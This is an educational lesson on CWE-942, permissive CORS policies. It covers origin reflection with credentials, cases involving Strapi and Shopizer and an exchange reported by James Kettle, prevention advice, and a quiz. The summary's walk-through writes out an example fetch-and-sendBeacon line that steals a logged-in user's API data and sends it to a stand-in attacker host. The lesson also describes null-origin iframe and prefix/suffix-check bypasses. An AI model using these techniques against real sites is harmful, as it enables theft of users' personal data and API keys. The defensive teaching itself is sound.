<!--
  Sources:
  https://cwe.mitre.org/data/definitions/942.html
  https://portswigger.net/research/exploiting-cors-misconfigurations-for-bitcoins-and-bounties (James Kettle, AppSec USA 2016: bitcoin exchange reflecting any origin with credentials and leaking the user's API key, patched about 20 minutes after the report; a second exchange trusting any origin that started with its own domain; "null" origin via sandboxed iframes; Vary: Origin)
  https://portswigger.net/web-security/cors (origin reflection, null origin, trusted subdomains with XSS, trusted http:// origins)
  https://cheatsheetseries.owasp.org/cheatsheets/CORS_Security_Cheat_Sheet.html (exact allowlists, don't trust all subdomains)
  https://github.com/strapi/strapi/security/advisories/GHSA-9329-mxxw-qwf8 (CVE-2025-53092: Strapi's default CORS config, origin '*' with credentials: true, reflects the Origin; the advisory says 5.20.0 changed how a configured origin list is matched but not the default, and recommends an explicit origin list)
  https://nvd.nist.gov/vuln/detail/CVE-2025-51605 (Shopizer 3.2.7: same pattern, Origin echoed with credentials enabled)
  https://fetch.spec.whatwg.org/#http-cors-protocol (credentialed responses can't use "*"; the browser compares the echoed origin)
  https://www.chromium.org/updates/same-site (Chrome treats cookies without SameSite as Lax; cross-site cookies need SameSite=None; Secure)
  https://privacysandbox.google.com/blog/update-on-plans-for-privacy-sandbox-technologies (Chrome keeps allowing third-party cookies by default)
-->
# CWE-942
order: 38
name: Permissive Cross-domain Security Policy with Untrusted Domains
short: Permissive CORS Policy
category: Web & Requests

## Summary
The same-origin policy is the wall that stops `evil.example` from reading your bank's pages in another tab. Its page can make the browser *send* a request to `bank.example` (that's what CSRF abuses), but it can't *read* the reply. CORS (Cross-Origin Resource Sharing) is the door in that wall: a server answers with `Access-Control-Allow-Origin: https://app.example.com` to say "this one other site may read my responses". If it also sends `Access-Control-Allow-Credentials: true`, that site may read responses to requests that carried the user's cookies.

The bug is a door that opens for anyone. The browser won't allow the lazy `Access-Control-Allow-Origin: *` together with credentials, so the "fix" that ends up in many codebases is to copy whatever `Origin` header the request had into the response. Now every origin is allowed, with cookies.

A walk-through: Alice is logged in to `app.example.com`, whose API at `/api/me` returns her email and API key. She visits Mallory's `cute-cats.example`, which runs:

`fetch("https://app.example.com/api/me", {credentials: "include"}).then(r => r.text()).then(t => navigator.sendBeacon("https://cute-cats.example/loot", t))`

The browser sends the request with Alice's cookie and `Origin: https://cute-cats.example`. (For a cross-site request like this one, that needs a session cookie marked `SameSite=None`, which APIs called from other sites use, and a browser that doesn't block third-party cookies. A trusted subdomain such as `blog.example.com` is same-site, so it gets even `SameSite=Lax` cookies.) The server echoes that origin and adds `Allow-Credentials: true`. The browser checks the reply, sees its own origin named, and hands the body to Mallory's script, which posts it home. Unlike CSRF, Mallory doesn't just *trigger* an action, she *reads* the answer.

Hand-written checks fail in the same way: `origin.endsWith("example.com")` also lets in `https://evilexample.com`, `startsWith("https://example.com")` lets in `https://example.com.evil.net`, and allowing the origin `null` lets in any page that puts itself in a sandboxed iframe.

## Impact
Anything the logged-in user can *see* through the API, any website they visit can see too: personal data, account settings, CSRF tokens (which then defeats CSRF protection) and API keys. With a stolen API key or CSRF token, reading turns into acting as the user.

A real case: in his 2016 research *Exploiting CORS misconfigurations for Bitcoins and bounties*, **James Kettle** of PortSwigger found a bitcoin exchange whose API reflected any origin with credentials. Any web page a logged-in user visited could read the user's private API key and, with it, move their bitcoins. The exchange fixed it about 20 minutes after his report. A second exchange trusted every origin that *started* with its own domain name, so a domain the attacker registered with that prefix was trusted too.

The pattern hasn't gone away: in 2025, **Strapi** (CVE-2025-53092) and **Shopizer** (CVE-2025-51605) were both found reflecting the request's `Origin` with credentials allowed. In Strapi this is the default CORS configuration, and according to the advisory upgrading doesn't change that default: the fix is to configure an explicit list of origins.

## Prevention
- Keep an explicit allowlist of full origins (scheme, host and port, e.g. `https://app.example.com`) and compare with exact string equality. Never echo the `Origin` header back unchecked.
- Use your framework's CORS settings with a list of origins (`flask-cors`, the Express `cors` package, Spring `CorsConfiguration`, ASP.NET `WithOrigins`) instead of a hand-written header. Never use `origin: true`, `SetIsOriginAllowed(_ => true)` or an `*` pattern together with credentials.
- Never use `endsWith`, `startsWith`, `contains` or an unanchored regex on origins, and never allowlist `null`. If you must allow subdomains, parse the origin and compare the host against an exact list.
- Allow only `https://` origins. A trusted `http://` origin lets a network attacker inject a script there and read your HTTPS API through it.
- Every origin you trust is part of your security boundary: an XSS bug on `blog.example.com` becomes a data leak on the API if you trust it. Trust as few as possible.
- When you set `Access-Control-Allow-Origin` from the request, also send `Vary: Origin` so caches don't hand one origin's answer to another.
- CORS controls who may *read* responses, not who may *send* requests. Keep CSRF protection on state-changing endpoints.

## Quiz
Q: Why do so many vulnerable apps copy the request's `Origin` into `Access-Control-Allow-Origin` instead of sending `*`?
- [ ] Because `*` is slower for the browser to check
- [x] Because browsers refuse to give the response to the page when `*` is combined with credentials, and echoing the origin makes that error go away
- [ ] Because `*` only works for GET requests
- [ ] Because the CORS specification requires the origin to be echoed
> For a request sent with credentials, browsers reject `*` and require the exact origin of the calling page. Echoing the request's `Origin` "fixes" the console error, and in doing so allows every website on the internet to read responses with the user's cookies. Speed and HTTP methods have nothing to do with it, and the spec says to name the origins you *trust*, not whichever one asked.

Q: An API allows an origin if `origin.endsWith("example.com")`. Which origin gets in that shouldn't?
- [ ] `https://app.example.com`
- [x] `https://evilexample.com`
- [ ] `https://example.com`
- [ ] `https://example.com.evil.net`
> Anyone can register `evilexample.com`, and it ends with `example.com`. `app.example.com` and `example.com` are presumably intended, and `example.com.evil.net` would get past a `startsWith` check, not this one. The fix is to compare the whole origin exactly against a list.

Q: A developer adds `null` to the CORS allowlist so that pages opened from local files can call the API during testing. Why is that dangerous?
- [ ] It isn't, because only local files send `Origin: null`
- [ ] It disables the same-origin policy for the whole browser
- [x] Any website can make its requests come from origin `null`, for example from a sandboxed iframe
- [ ] Browsers then send the user's cookies to every site
> A page inside `<iframe sandbox="allow-scripts" srcdoc="...">` gets an opaque origin, which browsers send as `Origin: null`. So "trust null" means "trust any attacker who adds one iframe". It doesn't change the browser's global rules or where cookies go; it just opens this API to everyone. For local testing, serve the page from `http://localhost` and allow that only in the development configuration.

Q: The API's CORS policy only allows `https://app.example.com`. Does that protect `POST /account/email` from CSRF?
- [ ] Yes, because CORS blocks all cross-origin requests that aren't allowed
- [x] No, because CORS decides who can read responses; it doesn't stop a cross-site form POST from being sent
- [ ] Yes, as long as `Access-Control-Allow-Credentials` is not set
- [ ] No, because CORS only applies to GET requests
> CORS relaxes the read side of the same-origin policy. It doesn't stop the browser from *sending* simple requests such as form POSTs, and a server that only adds CORS headers to its responses still acts on them. Whether the user's cookie goes along is decided by its `SameSite` attribute, not by CORS. A tight CORS policy and CSRF protection are two separate controls, and you need both.

Q: Your API trusts every origin matching `https://*.example.com` with credentials. The marketing team runs a blog at `blog.example.com` with an old plugin that has a stored XSS bug. What follows?
- [ ] Nothing, since the blog doesn't have access to the API's cookies
- [ ] Only blog users are affected
- [x] An attacker's script running on the blog can read any logged-in user's API data, because the API trusts that origin
- [ ] The browser blocks it, because subdomains are always treated as untrusted
> Allowlisting an origin means trusting every script that ever runs there. The XSS lets the attacker run code on `blog.example.com`, and from there a `fetch(..., {credentials: "include"})` to the API carries the user's API cookie and is readable, because the API's policy names that origin. Trust only the origins that really need the API.
